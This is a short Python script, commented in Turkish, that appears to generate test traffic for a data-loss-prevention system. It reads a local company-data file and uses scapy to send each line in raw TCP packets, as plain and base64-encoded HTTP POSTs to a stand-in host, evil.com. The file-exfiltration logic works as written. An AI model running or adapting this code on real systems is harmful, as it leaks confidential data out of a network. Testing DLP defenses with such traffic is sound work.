import time
import base64
from scapy.all import send, IP, TCP, Raw

# Hedef IP (Temsili olarak Google DNS'e atıyoruz gibi yapalım)
TARGET_IP = "8.8.8.8"

def steal_file(filename):
    print(f"[HACKER] '{filename}' dosyası aranıyor...")
    
    try:
        # 1. Dosyayı Oku
        with open(filename, 'r', encoding='utf-8') as f:
            content = f.read()
        
        print(f"[HACKER] Dosya okundu! Boyut: {len(content)} karakter.")
        print("[HACKER] Veri sızdırma başlatılıyor...")

        # 2. Veriyi Parçala (Gerçek hayatta paket paket gider)
        # Her satırı ayrı bir paket gibi yollayalım ki ekranda aksiyon olsun.
        lines = content.split('\n')
        
        for line in lines:
            if not line.strip(): continue # Boş satırları atla
            
            # YÖNTEM A: Açık Metin Olarak Kaçır (DLP yakalamalı)
            payload_plain = f"POST /upload HTTP/1.1\r\nHost: evil.com\r\nContent: {line}"
            
            print(f" -> Sızdırılıyor (Plain): {line[:30]}...")
            send(IP(dst=TARGET_IP)/TCP(dport=80)/Raw(load=payload_plain), verbose=0)
            time.sleep(0.5) # Biraz bekle, şov olsun

            # YÖNTEM B: Şifreli (Base64) Kaçır (DLP bunu da yakalamalı)
            encoded = base64.b64encode(line.encode()).decode()
            payload_enc = f"POST /upload HTTP/1.1\r\nHost: evil.com\r\nData: {encoded}"
            
            print(f" -> Sızdırılıyor (Encrypted): {encoded[:30]}...")
            send(IP(dst=TARGET_IP)/TCP(dport=80)/Raw(load=payload_enc), verbose=0)
            time.sleep(0.5)

        print("\n[HACKER] DOSYA BAŞARIYLA ÇALINDI! Operasyon Tamam.")

    except FileNotFoundError:
        print("Dosya bulunamadı! Lütfen 'sirket_verileri.txt' oluşturun.")

if __name__ == "__main__":
    steal_file("sirket_verileri.txt")